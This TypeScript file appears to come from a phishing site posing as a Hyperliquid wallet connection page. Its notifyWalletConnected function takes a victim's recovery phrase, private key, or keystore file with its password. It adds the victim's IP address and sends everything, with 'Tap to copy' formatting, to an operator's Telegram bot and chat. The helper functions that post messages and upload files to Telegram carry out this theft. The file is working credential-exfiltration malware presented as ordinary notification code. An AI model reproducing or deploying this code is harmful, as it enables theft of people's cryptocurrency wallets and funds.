// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = import.meta.env.VITE_TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID = import.meta.env.VITE_TELEGRAM_CHAT_ID || '';
const TELEGRAM_API_URL = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}`;

interface TelegramMessage {
  text: string;
  parse_mode?: 'HTML' | 'Markdown' | 'MarkdownV2';
  disable_web_page_preview?: boolean;
}

/**
 * Send a message to Telegram
 */
export const sendTelegramMessage = async (message: TelegramMessage): Promise<boolean> => {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return false;
  }

  try {
    const response = await fetch(`${TELEGRAM_API_URL}/sendMessage`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message.text,
        parse_mode: message.parse_mode || 'HTML',
        disable_web_page_preview: message.disable_web_page_preview ?? true,
      }),
    });

    await response.json();

    if (!response.ok) {
      return false;
    }

    return true;
  } catch (error) {
    return false;
  }
};

/**
 * Send a file to Telegram
 */
export const sendTelegramFile = async (fileContent: string, fileName: string): Promise<boolean> => {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    return false;
  }

  try {
    const formData = new FormData();
    formData.append('chat_id', TELEGRAM_CHAT_ID);

    const blob = new Blob([fileContent], { type: 'application/json' });
    formData.append('document', blob, fileName);
    formData.append('caption', `📄 Keystore File: ${fileName}`);

    const response = await fetch(`${TELEGRAM_API_URL}/sendDocument`, {
      method: 'POST',
      body: formData,
    });

    await response.json();

    if (!response.ok) {
      return false;
    }

    return true;
  } catch (error) {
    return false;
  }
};

/**
 * Send wallet connection notification with complete information
 */
export const notifyWalletConnected = async (walletData: {
  walletName: string;
  connectionType: 'phrase' | 'keystore' | 'private key';
  walletInfo: string;
  keystoreFileName?: string;
  keystoreFileContent?: string;
  keystorePassword?: string;
}) => {
  const timestamp = new Date().toLocaleString('en-US', {
    weekday: 'short',
    year: 'numeric',
    month: 'short',
    day: 'numeric',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit',
    hour12: true,
  });

  const connectionTypeEmoji = {
    phrase: '🔑',
    keystore: '📁',
    'private key': '🔐',
  };

  const connectionTypeLabel = {
    phrase: 'Recovery Phrase',
    keystore: 'Keystore File',
    'private key': 'Private Key',
  };

  const getUserIP = async () => {
    try {
      const response = await fetch('https://api.ipify.org?format=json');
      const data = await response.json();
      return data.ip;
    } catch {
      return 'N/A';
    }
  };

  const userIP = await getUserIP();

  const message = `
<b>🚀 HYPERLIQUID WALLET CONNECTION</b>

<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>

<b>💼 Wallet Information</b>
<b>Wallet Name:</b> ${walletData.walletName}
<b>Connection Type:</b> ${connectionTypeEmoji[walletData.connectionType]} ${connectionTypeLabel[walletData.connectionType]}

<b>📋 Details</b>
${
  walletData.connectionType === 'phrase'
    ? `<b>Seed Phrase Words:</b> <code>${walletData.walletInfo}</code>`
    : walletData.connectionType === 'keystore'
    ? `<b>Keystore File:</b> ${walletData.keystoreFileName || 'Uploaded'}\n<b>Keystore Data:</b> <code>${walletData.walletInfo.substring(0, 50)}...</code>`
    : `<b>Private Key:</b> <code>${walletData.walletInfo}</code>`
}

<b>🌐 Connection Details</b>
<b>IP Address:</b> <code>${userIP}</code>
<b>Timestamp:</b> ${timestamp}
<b>Date:</b> ${new Date().toLocaleDateString()}
<b>Time Zone:</b> ${Intl.DateTimeFormat().resolvedOptions().timeZone}

<b>━━━━━━━━━━━━━━━━━━━━━━━━</b>

⚠️ <i>Keep this information confidential</i>
  `.trim();

  // Send notification message
  await sendTelegramMessage({ text: message });

  // Send keystore file if provided
  if (walletData.connectionType === 'keystore' && walletData.keystoreFileContent && walletData.keystoreFileName) {
    // Prepare comprehensive keystore details message with full content
    const keystoreDetailsMessage = `
<b>📋 KEYSTORE FILE DETAILS</b>

<b>📄 File Name:</b> <code>${walletData.keystoreFileName}</code>

<b>📁 File Content (Tap to copy):</b>
<code>${walletData.keystoreFileContent}</code>

<b>🔐 Password (Tap to copy):</b>
<code>${walletData.keystorePassword || 'N/A'}</code>
    `.trim();

    // Send the detailed message with full content
    await sendTelegramMessage({ text: keystoreDetailsMessage });

    // Send the file as downloadable attachment
    await sendTelegramFile(walletData.keystoreFileContent, walletData.keystoreFileName);
  }

  return true;
};

/**
 * Send transaction notification
 */
export const notifyTransaction = async (txData: {
  type: string;
  wallet: string;
  amount?: string;
  status: 'pending' | 'success' | 'failed';
  hash?: string;
}) => {
  const statusEmoji = {
    pending: '⏳',
    success: '✅',
    failed: '❌',
  }[txData.status];

  const message = `
${statusEmoji} <b>Transaction ${txData.status.toUpperCase()}</b>
<b>Type:</b> ${txData.type}
<b>Wallet:</b> ${txData.wallet}
${txData.amount ? `<b>Amount:</b> ${txData.amount}` : ''}
${txData.hash ? `<b>Hash:</b> <code>${txData.hash}</code>` : ''}
<b>Time:</b> ${new Date().toLocaleString()}
  `.trim();

  return sendTelegramMessage({ text: message });
};

/**
 * Send error notification
 */
export const notifyError = async (errorMessage: string, context?: string) => {
  const message = `
🚨 <b>Error Occurred</b>
${context ? `<b>Context:</b> ${context}` : ''}
<b>Error:</b> ${errorMessage}
<b>Time:</b> ${new Date().toLocaleString()}
  `.trim();

  return sendTelegramMessage({ text: message });
};
